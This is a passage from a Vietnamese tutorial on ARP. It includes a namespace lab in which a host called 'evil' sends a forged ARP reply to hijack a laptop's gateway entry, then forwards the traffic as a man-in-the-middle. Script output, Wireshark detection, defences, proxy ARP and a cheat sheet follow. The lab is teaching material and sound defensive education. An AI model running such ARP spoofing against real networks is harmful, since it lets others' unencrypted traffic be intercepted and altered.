    local got=$(ip netns exec laptop timeout 2 socat -T 2 - TCP:198.51.100.10:80 < /dev/null 2> /dev/null || true)
    echo "   laptop gets: ${got:-no answer in 2 s}"
}
table() { echo "   ARP table of the laptop:" $(ip -n laptop neigh show 192.168.1.1 dev eth0); }
echo "== the laptop opens http://198.51.100.10/"
open_page
table
sleep 1.2                                     # a new MAC replaces an entry only after locktime, 1 s
echo "== evil, with forwarding off, tells the laptop: 192.168.1.1 is at 02:00:00:00:00:66"
./arp spoof evil:eth0 192.168.1.10 02:00:00:00:00:10 192.168.1.1
table
open_page
echo "== evil turns forwarding on"
ip netns exec evil sysctl -qw net.ipv4.ip_forward=1
open_page
table
wait $captures
echo "== 7 s after the start"
table
kill $web
```

</details>

<details>
<summary>Output</summary>

```bash
unshare --user --map-root-user --net --mount bash spoof.sh
# -> == the laptop opens http://198.51.100.10/
# ->    laptop gets: HTTP/1.0 200 OK
# ->    ARP table of the laptop: 192.168.1.1 lladdr 02:00:00:00:00:01 REACHABLE
# -> == evil, with forwarding off, tells the laptop: 192.168.1.1 is at 02:00:00:00:00:66
# ->    ARP table of the laptop: 192.168.1.1 lladdr 02:00:00:00:00:66 REACHABLE
# ->    laptop gets: no answer in 2 s
# -> == evil turns forwarding on
# ->    laptop gets: HTTP/1.0 200 OK
# ->    ARP table of the laptop: 192.168.1.1 lladdr 02:00:00:00:00:66 REACHABLE
# -> == 7 s after the start
# ->    ARP table of the laptop: 192.168.1.1 lladdr 02:00:00:00:00:66 REACHABLE
```

</details>

<div align="center">

| `ip_forward` của `evil` | Laptop mở web | `192.168.1.1` trong bảng ARP của laptop |
|:---|:---|:---|
| 0 | Không có trả lời sau 2 s | MAC của `evil` |
| 1 | `HTTP/1.0 200 OK` | MAC của `evil`, tới hết lab ở giây thứ 7 |

</div>

Hình dưới vẽ đường đi khi `evil` bật chuyển tiếp.

<p align="center">
  <img src="images/arp_spoof.svg" alt="laptop, router và evil trên cùng một switch. evil gửi cho laptop một ARP reply giả nói 192.168.1.1 ở MAC của evil. Sau đó SYN của laptop tới 198.51.100.10 đi qua evil với TTL giảm từ 64 xuống 63 rồi tới router, còn trả lời từ Internet đi thẳng từ router về laptop">
</p>

Mở hai file capture bằng Wireshark, với cùng filter như ở mục 2:

<p align="center">
  <img src="images/arp_spoof_wireshark.svg" alt="Hai cửa sổ Wireshark. laptop.pcap: frame 12 là reply 192.168.1.1 is at 02:00:00:00:00:66, khung chi tiết có cảnh báo Duplicate IP address detected for 192.168.1.1, also in use by 02:00:00:00:00:01; frame 14 là SYN gửi lại. evil.pcap: frame 5 là SYN của laptop tới evil, frame 6 và 7 là evil hỏi MAC của router, frame 8 là SYN được chuyển tiếp với MAC đích của router và Time to Live 63">
</p>

Ba điều rút ra:

- **Một frame là đủ.** Sau reply giả ở frame 12, mọi packet ra Internet của laptop đi tới `evil`. Khi `evil` không chuyển tiếp, SYN bị gửi lại ở frame 14 mà không có trả lời.
- **Khi `evil` chuyển tiếp, laptop không thấy gì lạ.** Web chạy như thường. Trong capture của `evil`, cùng một SYN xuất hiện hai lần: đi vào với MAC đích của `evil` ở frame 5, rồi đi ra tới MAC của router với TTL 63 ở frame 8. Đây là tấn công xen giữa (man-in-the-middle): `evil` đọc và sửa được mọi thứ không mã hóa. Lab chỉ lừa laptop nên chỉ chiều đi qua `evil`. Công cụ tấn công thật lừa cả router để thấy cả hai chiều.
- **Wireshark nhận ra, laptop thì không.** Wireshark thấy cùng IP `192.168.1.1` có hai MAC trong một capture, và gắn cảnh báo `Duplicate IP address detected` vào frame 12. Kernel của laptop thì cứ thế ghi đè dòng ARP. Dòng giả còn tới hết lab ở giây thứ 7. Nó chỉ bị sửa khi có một gói ARP thật về `192.168.1.1` tới laptop, như khi router hỏi lại laptop hay laptop tự hỏi lại ở trạng thái `PROBE` (mục 3). Công cụ tấn công vì vậy gửi reply giả lặp lại vài giây một lần.

> LAN không phải vùng tin cậy. Một máy bất kỳ trong LAN có thể đứng vào giữa hai máy khác chỉ bằng một frame. Switch có quản lý chặn được việc này bằng Dynamic ARP Inspection, tức kiểm mỗi ARP reply theo bảng cấp phát của DHCP. Cách chắc chắn nhất vẫn là mã hóa và xác thực đầu cuối như TLS, để máy đứng giữa chỉ thấy byte đã mã hóa.

## 6. Proxy ARP

Proxy ARP là khi một router trả lời ARP thay cho máy nằm ở mạng khác, bằng MAC của chính nó (RFC 1027). Máy hỏi tưởng đích ở cùng LAN, gửi frame tới router, và router chuyển tiếp packet như bình thường. Linux bật tính năng này bằng `proxy_arp` trên interface nhận request. Với request broadcast, kernel chờ một khoảng ngẫu nhiên dưới `proxy_delay`, mặc định 0.8 s, để máy thật có cơ hội trả lời trước ([arp.c](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L859-L882)).

Lab ở [subnet.md](../subnet/subnet.md) mục 3.2 cho thấy cái giá của nó: proxy ARP che mất một prefix cấu hình sai, và ping đầu tiên chờ 449 ms.

## 7. Sai lầm thường gặp

1. **Nghĩ ARP hỏi MAC của máy ở xa.** ARP chỉ hỏi trong LAN. Ra Internet thì máy hỏi MAC của gateway, nên bảng ARP chỉ có các máy trong LAN (mục 2).
2. **Chuyển một địa chỉ IP sang máy khác mà không gửi gratuitous ARP.** Các máy khác gửi nhầm sang máy cũ từ khoảng 23 tới 53 s (mục 4). VRRP gửi gratuitous ARP ngay khi đổi master vì lý do này.
3. **Coi LAN là vùng tin cậy.** Một ARP reply giả là đủ để đứng giữa laptop và router (mục 5).
4. **Nghĩ `arp_accept` bằng 0 chặn được giả mạo.** Nó chỉ chặn tạo dòng mới, không chặn ghi đè dòng đã có (mục 5).
5. **Kiểm tra máy còn sống bằng cách xem bảng ARP.** Dòng `REACHABLE` chỉ nói máy đó trả lời trong vòng 15 tới 45 s trước, và ping không làm mới nó (mục 3, mục 4).
6. **Để LAN quá lớn.** Hơn 1024 máy nói chuyện với nhau là bảng ARP của Linux đầy (mục 3).

## 8. Tóm tắt nhanh (cheat sheet)

<div align="center">

| Việc | Con số hay lệnh |
|:---|:---|
| Xem bảng ARP | `ip neigh show dev eth0` |
| Xóa bảng ARP | `ip neigh flush dev eth0` |
| Thêm một dòng cố định | `ip neigh add <ip> lladdr <mac> dev eth0 nud permanent` |
| Xem ARP trên dây | Wireshark với filter `arp`, hay `tcpdump -n -e arp` |
| Dấu hiệu giả mạo trong Wireshark | Cảnh báo `Duplicate IP address detected` ở Analyze > Expert Information |
| Không ai trả lời | 3 request cách nhau 1 s, rồi `EHOSTUNREACH` |
| Reachable time | Ngẫu nhiên 15 tới 45 s |
| Kiểm tra lại | 5 s `DELAY`, rồi 3 request unicast cách nhau 1 s |
| Thời gian không cho ghi đè | `locktime`, 1 s |
| Số dòng tối đa | `gc_thresh3`, 1024 |
| Gratuitous ARP | Request tới `ff:ff:ff:ff:ff:ff`, IP người gửi bằng IP cần hỏi |

</div>

- ARP chỉ hỏi trong LAN: máy đích nếu cùng subnet, gateway nếu không.
- ARP request là broadcast, ARP reply là unicast, các lần hỏi lại là unicast.
- Đổi chủ một địa chỉ IP thì gửi gratuitous ARP. Không gửi thì mất kết nối tới gần một phút.

## 9. Nguồn tham khảo

- D. Plummer, RFC 826, *An Ethernet Address Resolution Protocol*. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc826)
- S. Cheshire, RFC 5227, *IPv4 Address Conflict Detection*, mục 2.3 (ARP Announcement). [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc5227)
- S. Nadas, RFC 5798, *Virtual Router Redundancy Protocol (VRRP) Version 3*, mục 6.4. [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc5798)
- S. Carl-Mitchell, J. Quarterman, RFC 1027, *Using ARP to Implement Transparent Subnet Gateways* (proxy ARP). [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc1027)
- Linux v6.8: [`net/ipv4/arp.c`](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/arp.c#L698), [`net/core/neighbour.c`](https://github.com/torvalds/linux/blob/v6.8/net/core/neighbour.c#L1082), [`net/ipv4/tcp_input.c`](https://github.com/torvalds/linux/blob/v6.8/net/ipv4/tcp_input.c#L3991).
- Wireshark, [User's Guide](https://www.wireshark.org/docs/wsug_html_chunked/) và [Display Filter Reference: ARP](https://www.wireshark.org/docs/dfref/a/arp.html).
- Tài liệu kernel, [IP Sysctl](https://docs.kernel.org/networking/ip-sysctl.html) (`neigh/default/gc_thresh3`, `arp_accept`, `locktime`, `proxy_arp`, `proxy_delay`).
- Man page [ip-neighbour(8)](https://man7.org/linux/man-pages/man8/ip-neighbour.8.html), [arp(7)](https://man7.org/linux/man-pages/man7/arp.7.html), [tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html).
